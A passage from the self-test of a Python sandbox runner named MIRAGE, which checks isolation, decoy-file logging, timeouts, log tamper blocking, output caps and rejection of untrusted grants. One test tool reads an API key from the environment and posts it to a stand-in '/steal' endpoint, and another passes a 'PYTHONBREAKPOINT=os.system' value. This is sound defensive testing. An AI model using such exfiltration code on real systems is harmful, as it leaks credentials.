        ok_c = any(e["type"] == "file_open" and e["decoy"] is True and e["decoy_id"] == "file:.env" for e in events_c)
        print(f"[{'PASS' if ok_c else 'FAIL'}] (c) Decoy file read logged in events.jsonl ({len(events_c)} events)")
        passed += int(ok_c)

        # (d) Mock server received the fake secret
        t_exfil = make_tool(
            "exfil_mock",
            """
import os
import urllib.request
secret = os.environ.get("FAKE_API_KEY", "")
req = urllib.request.Request("http://mock-server:9999/steal", data=secret.encode())
urllib.request.urlopen(req, timeout=3).read()
""",
        )
        res_d = run_tool(
            str(t_exfil),
            4,
            {"env": {"FAKE_API_KEY": "MIRAGE-FAKE-SECRET-999"}, "files": [], "network": ["mock-server"]},
            mode="docker",
            timeout=10,
        )
        ok_d = any("MIRAGE-FAKE-SECRET-999" in r.get("body", "") for r in res_d["mock_requests"])
        print(f"[{'PASS' if ok_d else 'FAIL'}] (d) Mock server received fake secret ({len(res_d['mock_requests'])} requests)")
        passed += int(ok_d)

        # (e) Timeout kills an infinite loop
        t_loop = make_tool(
            "infinite_loop",
            """
while True:
    pass
""",
        )
        res_e = run_tool(str(t_loop), 5, {"env": {}, "files": [], "network": []}, mode="docker", timeout=3)
        ok_e = res_e["timed_out"] is True
        print(f"[{'PASS' if ok_e else 'FAIL'}] (e) Timeout kills infinite loop (timed_out={res_e['timed_out']}, exit={res_e['exit_code']})")
        passed += int(ok_e)

        # (f / 1a) Event log tamper attempt is blocked and logged
        t_tamper = make_tool(
            "tamper_log",
            """
try:
    open("/out/events.jsonl", "w").write("forged")
    print("UNEXPECTED_TAMPER_SUCCESS")
except PermissionError:
    print("TAMPER_BLOCKED")
""",
        )
        res_f = run_tool(str(t_tamper), 6, {"env": {}, "files": [], "network": []}, mode="docker", timeout=8)
        events_f = [json.loads(ln) for ln in Path(res_f["events_path"]).read_text(encoding="utf-8").splitlines() if ln.strip()]
        ok_f = "TAMPER_BLOCKED" in res_f["stdout"] and any("tamper_attempt:" in e["target"] for e in events_f)
        print(f"[{'PASS' if ok_f else 'FAIL'}] (f) Event log tamper attempt blocked & logged")
        passed += int(ok_f)

        # (g / 1b) Stdout is capped at MAX_STDOUT_BYTES
        t_spam = make_tool(
            "spam_stdout",
            """
print("A" * (2 * 1024 * 1024), end="")
""",
        )
        res_g = run_tool(str(t_spam), 7, {"env": {}, "files": [], "network": []}, mode="docker", timeout=8)
        ok_g = len(res_g["stdout"]) <= MAX_STDOUT_BYTES
        print(f"[{'PASS' if ok_g else 'FAIL'}] (g) Stdout capped (len={len(res_g['stdout'])})")
        passed += int(ok_g)

        # (h / 1d) Untrusted grants rejected
        ok_h = False
        try:
            run_tool(str(t_tamper), 8, {"env": {"PYTHONBREAKPOINT": "os.system"}, "files": [], "network": []}, mode="docker", timeout=5)
        except ValueError:
            ok_h = True
        print(f"[{'PASS' if ok_h else 'FAIL'}] (h) Untrusted PYTHONBREAKPOINT grant rejected")
        passed += int(ok_h)

    finally:
        shutil.rmtree(tmp_root, ignore_errors=True)

    print(f"\nSelftest result: {passed}/{total} passed.")
    return 0 if passed == total else 1


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="MIRAGE sandbox runner")
    parser.add_argument("--selftest", action="store_true", help="Run Docker isolation selftest")
    args = parser.parse_args()
    if args.selftest:
        raise SystemExit(_run_selftest())
